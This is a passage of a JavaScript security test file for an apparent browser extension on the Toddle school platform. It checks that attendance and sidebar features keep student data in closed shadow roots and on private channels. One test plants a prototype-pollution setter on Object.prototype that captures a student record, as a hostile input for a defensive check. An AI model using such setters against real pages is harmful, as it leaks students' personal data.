  const mc = app("features/my-classes/index.tsx");
  /* Toddle's radios: a scripted click is ignored, and so is the trusted
     click Chrome hands on to a radio when a script clicked its label */
  const group = mc.slice(mc.indexOf("function onGroupClick("));
  assert.match(
    group,
    /if \(!e\.isTrusted\) \{\s*scripted = option;[\s\S]*?return;\s*\}\s*if \(scripted === option\) return;\s*setPending\(false\);/,
  );
  assert.match(
    mc,
    /\(e\) => \{\s*if \(selfClick \|\| !e\.isTrusted\) return;\s*onApply\(group\);/,
  );
  const sel = app("toddle/home/selectors.ts");
  const fn = sel.slice(sel.indexOf("export function popupButton("));
  assert.match(
    fn,
    /const popup = filterPopup\(group\);\s*if \(!popup\) return null;/,
  );
  assert.doesNotMatch(fn, /ownerDocument\.body/);
});

test("the home page features draw only in closed shadow roots, through the one mount", () => {
  for (const f of [
    "features/home/index.tsx",
    "features/teacher-names/index.tsx",
    "features/my-classes/index.tsx",
    "toddle/home/selectors.ts",
    "toddle/home/page-half.ts",
  ]) {
    const c = app(f);
    assert.doesNotMatch(
      c,
      /attachShadow|createElement\(|appendChild\(|\.style\b/,
      f,
    );
  }
  for (const f of [
    "features/teacher-names/index.tsx",
    "features/my-classes/index.tsx",
  ])
    assert.match(
      app(f),
      /import \{ type Mounted, mountFeature \} from "@\/runtime\/mount";/,
      f,
    );
});

/* The same for the sidebar: nothing it holds goes out on the window, and
   neither half answers anything a page script says. The page half's one
   window listener (the gradebook's student, from hook.js) can only ask for
   the panel to open for a numeric id; it never replies. */
test("a page script that comes later cannot make either half of the sidebar say anything", () => {
  const dir = new URL("../app/features/student-sidebar/", import.meta.url);
  for (const f of readdirSync(dir).filter((n) => /\.tsx?$/.test(n)))
    assert.doesNotMatch(
      readFileSync(new URL(f, dir), "utf8"),
      /addEventListener\("message"|window\.postMessage/,
      f,
    );
  const sb = code("student-sidebar.js");
  const listeners = [
    ...sb.matchAll(/addEventListener\("message", function \(ev\) \{/g),
  ];
  assert.equal(listeners.length, 1);
  const body = sb.slice(
    listeners[0].index,
    sb.indexOf("\n  });", listeners[0].index),
  );
  assert.match(body, /d\.type !== "TEE_OPEN_STUDENT"/);
  assert.doesNotMatch(body, /send\(|postMessage/);
  assert.match(body, /openStudent\(/);
  assert.doesNotMatch(sb, /HELLO/);
  // what it says is set as its own property: a setter a page script put on
  // Object.prototype is never handed the message
  assert.doesNotMatch(sb, /msg\.at\s*=/);
  assert.match(sb, /defineOwn\(msg, "at"/);
  // a port offered after the first task is never taken
  assert.match(
    sb,
    /setTimeout\(function \(\) \{\s*window\.removeEventListener\("tee-sidebar-port", takePort, true\);/,
  );
});

/* A portal renders outside its parent: from a feature on Toddle's page it
   would leave the closed shadow root for Toddle's own document, where page
   scripts can read it. Nothing that runs on Toddle's pages may use one
   (Radix's Tooltip, Dialog and Popover portal into document.body). */
test("nothing on Toddle's pages renders through a portal, out of its shadow root", async () => {
  const { readdirSync, statSync } = await import("node:fs");
  const walk = (u) =>
    readdirSync(u).flatMap((n) => {
      const c = new URL(n, u);
      return statSync(c).isDirectory() ? walk(new URL(`${n}/`, u)) : [c];
    });
  const onToddle = [
    ...walk(new URL("../app/content/", import.meta.url)),
    ...walk(new URL("../app/features/", import.meta.url)),
    ...walk(new URL("../app/toddle/", import.meta.url)),
  ].filter((u) => /\.tsx?$/.test(u.pathname) && !/\.test\./.test(u.pathname));
  assert.ok(onToddle.length > 3);
  for (const u of onToddle) {
    const c = readFileSync(u, "utf8");
    assert.doesNotMatch(
      c,
      /createPortal|Portal\b|ui\/(tooltip|dialog|popover|sheet|dropdown-menu|select)"/,
      u.pathname,
    );
  }
});

test("the gradebook's licence check fails closed, and gates every columns load", () => {
  const c = read("content.js");
  const fn = c.slice(
    c.indexOf("function licensed("),
    c.indexOf("function openLicencePage("),
  );
  assert.ok(
    !/!window\.TEELicence\s*\|\|/.test(fn),
    "no unlock when licence.js is missing",
  );
  assert.match(fn, /catch\s*\{\s*return false;/, "a throw locks, not unlocks");
  // loadData() sends gbxAssessment: each caller must sit behind licensed()
  const calls = c.split("loadData(").length - 1;
  assert.ok(calls >= 4, "loadData's definition and callers were found");
  const select = c.slice(c.indexOf('E.focus.addEventListener("change"'));
  assert.ok(
    select.indexOf('licensed("columns")') < select.indexOf("loadData("),
    "picking one assessment checks the licence before loading it",
  );
});

/* ---------- the Attendance dashboard, rebuilt (rebuild step 7) ---------- */

/* Its UI left the page world: what is shown is drawn in the extension's
   own world, in closed shadow roots. The page-world half reads Toddle and
   draws nothing. Review of 6 October 2026, findings A1 to A4
   (docs/security-review.md). */
test("the dashboard's page-world half draws nothing, and says nothing about a student while the feature is off", () => {
  const c = code("attendance-page.js");
  assert.doesNotMatch(
    c,
    /createElement\(|\.textContent\s*=|innerText|\.title\s*=|classList|setAttribute|appendChild|insertBefore|MutationObserver|requestAnimationFrame|TEE_ROSTER/,
  );
  assert.match(
    c,
    /if \(FEATURES && FEATURES\.on\("attendance"\)\) \{\s*var got = dashboard\(\);/,
  );
});

/* The page world's half of the dashboard, loaded in a vm on a stub page:
   what it leaves on window, and what listens. */
function attendanceHalf() {
  const listeners = [];
  const props = {};
  const win = {
    addEventListener: (type, fn, capture) =>
      listeners.push({ type, fn, capture }),
    removeEventListener: (type, fn) => {
      const i = listeners.findIndex((l) => l.type === type && l.fn === fn);
      if (i !== -1) listeners.splice(i, 1);
    },
    postMessage: () => {
      throw new Error("nothing is posted on the window");
    },
    location: {
      origin: "https://web.toddleapp.com",
      href: "https://web.toddleapp.com/platform/1/attendance-dashboard",
      pathname: "/platform/1/attendance-dashboard",
    },
    fetch: () => Promise.reject(new Error("no network here")),
  };
  const later = [];
  const ctx = createContext({
    window: win,
    document: {
      readyState: "complete",
      querySelector: () => null,
      querySelectorAll: () => [],
      addEventListener: () => {},
    },
    setInterval: () => 0,
    setTimeout: (fn) => later.push(fn),
    URL,
    Response,
    MessagePort,
    MessageEvent,
  });
  runInContext(read("attendance-page.js"), ctx);
  for (const k of Object.getOwnPropertyNames(win))
    props[k] = Object.getOwnPropertyDescriptor(win, k);
  return { win, listeners, props, later };
}

/* A1. The rows went out on the window: the extension's question carried
   its port in a window message, so any page script heard it, held the
   port and could answer first with rows of its own; and the page-world
   half answered any script that asked. Now one private MessageChannel,
   handed over at document_start, before Toddle's own scripts run. */
test("A1: the dashboard's rows go on a private channel, handed over before Toddle's own scripts run", () => {
  const bridge = code("sidebar-bridge.js");
  assert.match(
    bridge,
    /window\.dispatchEvent\(\s*new MessageEvent\("tee-attendance-port", \{ ports: \[attendance\.port2\] \}\),?\s*\)/,
  );
  assert.match(
    bridge,
    /Object\.defineProperty\(window, "__TEE_ATTENDANCE_PORT__", \{\s*value: attendance\.port1,?\s*\}\)/,
  );
  assert.doesNotMatch(bridge, /postMessage|addEventListener/);
  /* the page half: no window message listener, nothing posted on the
     window, the first port only, and only in the first task */
  const half = attendanceHalf();
  assert.deepEqual(
    half.listeners.map((l) => [l.type, l.capture]),
    [["tee-attendance-port", true]],
  );
  half.later.forEach((fn) => fn());
  assert.deepEqual(half.listeners, []);
  const c = code("attendance-page.js");
  assert.doesNotMatch(c, /window\.postMessage|addEventListener\("message"/);
  assert.match(
    c,
    /function takePort\(ev\) \{\s*window\.removeEventListener\(PORT_EVENT, takePort, true\);\s*var p = ev && ev\.ports && ev\.ports\[0\];\s*if \(PORT \|\| !p\) return;/,
  );
  /* what it says goes with the postMessage it took at document_start */
  assert.match(
    c,
    /var portPost = uncurry\(MessagePort\.prototype\.postMessage\);/,
  );
  assert.doesNotMatch(c, /PORT\.postMessage|port\.postMessage/);
  /* the extension's half listens on its own port only, and takes no
     element of Toddle's page for it (DOM clobbering) */
  const ch = readFileSync(
    new URL("../app/toddle/attendance/page-channel.ts", import.meta.url),
    "utf8",
  );
  assert.match(ch, /window\.__TEE_ATTENDANCE_PORT__ instanceof\s+MessagePort/);
  assert.doesNotMatch(ch, /addEventListener\("message"|window\.postMessage/);
  /* in the manifest, the page half is injected before the bridge, both at
     document_start, so its listener is there when the event is sent */
  const manifest = JSON.parse(
    readFileSync(new URL("../manifest.json", import.meta.url), "utf8"),
  );
  const where = (file) =>
    manifest.content_scripts.findIndex((cs) => cs.js.includes(file));
  const pageAt = manifest.content_scripts[where("src/attendance-page.js")];
  const bridgeAt = manifest.content_scripts[where("src/sidebar-bridge.js")];
  assert.equal(pageAt.world, "MAIN");
  assert.equal(pageAt.run_at, "document_start");
  assert.equal(bridgeAt.world, "ISOLATED");
  assert.equal(bridgeAt.run_at, "document_start");
  assert.ok(where("src/attendance-page.js") < where("src/sidebar-bridge.js"));
});

/* A2. TEE_ATTENDANCE_NOW was a public function on window: any page script
   could ask it any student's block, class and attendance mark, whether or
   not a dashboard switch was on. Now a private handle, which the sidebar's
   page half takes and removes before any page script runs. */
test("A2: no page script can ask the dashboard about a student", () => {
  const half = attendanceHalf();
  assert.equal(half.props.TEE_ATTENDANCE_NOW, undefined);
  const handle = half.props.__TEE_ATTENDANCE_PRIVATE__;
  assert.equal(handle.configurable, true);
  assert.ok(Object.isFrozen(handle.value));
  /* only the pure block reading stays public: text in, times out */
  assert.deepEqual(Object.keys(half.props.TEE_BLOCKS.value).sort(), [
    "blockIn",
    "textOf",
  ]);
  for (const f of readdirSync(new URL("../src/", import.meta.url)))
    assert.doesNotMatch(read(f), /TEE_ATTENDANCE_NOW/, f);
  const sb = code("student-sidebar.js");
  assert.match(
    sb,
    /var handle = window\.__TEE_ATTENDANCE_PRIVATE__;\s*delete window\.__TEE_ATTENDANCE_PRIVATE__;/,
  );
  /* the sidebar's half is injected after the dashboard's, both before any
     page script */
  const manifest = JSON.parse(
    readFileSync(new URL("../manifest.json", import.meta.url), "utf8"),
  );
  const order = manifest.content_scripts.flatMap((cs) => cs.js);
  assert.ok(
    order.indexOf("src/attendance-page.js") <
      order.indexOf("src/student-sidebar.js"),
  );
});

/* A3. The page-world half kept what it read in plain objects: a page
   script with a setter on Object.prototype for a student's id was handed
   that student, and a value it put there was read as one. */
test("A3: a page script's Object.prototype is never handed a student, nor read as one", () => {
  let api;
  const ctx = createContext({
    window: { __TEE_TEST_HOOK__: (a) => (api = a) },
  });
  runInContext(
    'Object.defineProperty(Object.prototype, "8001", { set(v) { globalThis.stolen = v; }, configurable: true });' +
      'Object.defineProperty(Object.prototype, "7", { set(v) { globalThis.stolenPeriod = v; }, configurable: true });',
    ctx,
  );
  runInContext(read("attendance-page.js"), ctx);
  const out = api.readStudents(
    {
      data: {
        node: {
          students: {
            edges: [
              {
                node: {
                  id: "8001",
                  yearGroup: { name: "Class of 2027", grade: { name: "G12" } },
                  enrolledPeriodsV2: [
                    {
                      period: { id: "7", label: "Block 1" },
                      isSelected: true,
                      course: { id: "7004", title: "Chemistry 1" },
                    },
                  ],
                },
              },
            ],
          },
        },
      },
    },
    "2026-10-01",
    {},
  );
  assert.equal(ctx.stolen, undefined);
  assert.equal(ctx.stolenPeriod, undefined);
  assert.equal(Object.getPrototypeOf(out.students), null);
  assert.equal(Object.getPrototypeOf(out.students["8001"].periods), null);
  assert.equal(out.students["8001"].grade, "G12");
  /* a year group a page script put on every object is not Toddle's */
  runInContext(
    'Object.prototype.yearGroup = { name: "planted" }; Object.prototype.id = "9";',
    ctx,
  );
  assert.deepEqual(Object.keys(api.yearGroupsIn({ data: { a: [{}] } })), []);
  const state = code("attendance-page.js");
  assert.match(state, /var STUDENTS = Object\.create\(null\);/);
  assert.match(state, /var LABELS = Object\.create\(null\);/);
});

/* A4. The dashboard's rules (Toddle's line hidden, the current block's
   border) went on the page once, unless an element with their id was
   there already: one on Toddle's page (DOM clobbering, or a page script)
   kept them off. Now the extension keeps its own style element, and puts
   it back if it is taken off (app/toddle/attendance/dashboard.test.ts
   runs it). */
test("A4: an element of Toddle's page with the rules' id does not keep them off", () => {
  const d = readFileSync(
    new URL("../app/toddle/attendance/dashboard.ts", import.meta.url),
    "utf8",
  );
  assert.doesNotMatch(d, /getElementById/);
  assert.match(
    d,
    /const mine = placed\.get\(doc\);\s*if \(mine\?\.isConnected\) return;/,
  );
});

/* The Excusals tab: Toddle's other answers on the dashboard are read
   for a student's year group, never changed, and the request goes as
   Toddle sent it (attendance-page.test.mjs runs it). Only the Students
   tab's own request is extended, as before. */
test("the Excusals tab: the dashboard extends only the Students tab's request; every other answer is read only", () => {
  const c = code("attendance-page.js");
  assert.match(c, /var OP = "getStudentTabsAllAttendanceDetails";/);
  assert.match(
    c,
    /if \(init\.body\.indexOf\(OP\) === -1\) \{\s*if \(!onDashboard\(window\.location\.pathname\)\)\s*return origFetch\.apply\(this, arguments\);\s*return readOnly\(origFetch\.apply\(this, arguments\)\);\s*\}/,
  );
  const ro = c.slice(
    c.indexOf("function readOnly("),
    c.indexOf("var origFetch"),
  );
  assert.match(ro, /return res;\s*\}\);\s*\}$/m);
  assert.doesNotMatch(ro, /new Response|JSON\.stringify/);
});

test("the dashboard's extension-world half: the allow-list's own query text, digits-only ids", () => {
  for (const f of [
    "toddle/attendance/page-channel.ts",
    "toddle/attendance/teachers.ts",
  ])
    assert.doesNotMatch(app(f), /createPortal|Portal\b/, f);
  /* no query text of its own: hook.js runs only the list's, word for word */
  const t = app("toddle/attendance/teachers.ts");
  assert.match(t, /new MessageChannel\(\)/);
  assert.doesNotMatch(t, /query tee|node\(id:/);
  assert.match(t, /Q\.classTeachers\(part\.length\)/);
  /* every class id it sends is digits only */
  assert.ok(t.includes(".filter((id) => /^\\d{1,30}$/.test(id))"));
});

/* My classes, switched on or off: the first page Toddle sent moments ago is
   answered again instead of asking Toddle. Only for the one load the
   extension's world asks for on its private port, only for the same
   request, only for a short while; and what is kept never goes on the port. */
test("the kept first page of the course list is used only for the load the extension asked for", () => {
  const c = code("courses-page.js");
  /* set in one place only: the port's refetch, after Toddle's own load */
  const sets = [...c.matchAll(/serveFirstPage = Date\.now\(\)/g)];
  assert.equal(sets.length, 1);
  assert.match(
    c,
    /if \(typeof d\.since !== "number" \|\| lastFeedAsked >= d\.since\) return;\s*serveFirstPage = Date\.now\(\) \+ 5000;/,
  );
  /* spent on use, the same request only, and fresh only */
  assert.match(
    c,
    /kept\.key === key &&\s*Date\.now\(\) < serveFirstPage &&\s*Date\.now\(\) - kept\.at < FIRST_PAGE_FOR_MS\s*\) \{\s*serveFirstPage = 0;/,
  );
  assert.match(c, /var FIRST_PAGE_FOR_MS = 120000;/);
  /* never told to the extension's world: the port carries the state only */
  const posts = [...c.matchAll(/portPost\(PORT, \{\s*type: "(\w+)"/g)].map(
    (m) => m[1],
  );
  assert.deepEqual(posts, ["state"]);
  assert.doesNotMatch(
    c.slice(c.indexOf("function tell()"), c.indexOf("function onAsk(")),
    /FIRST_PAGE/,
  );
});
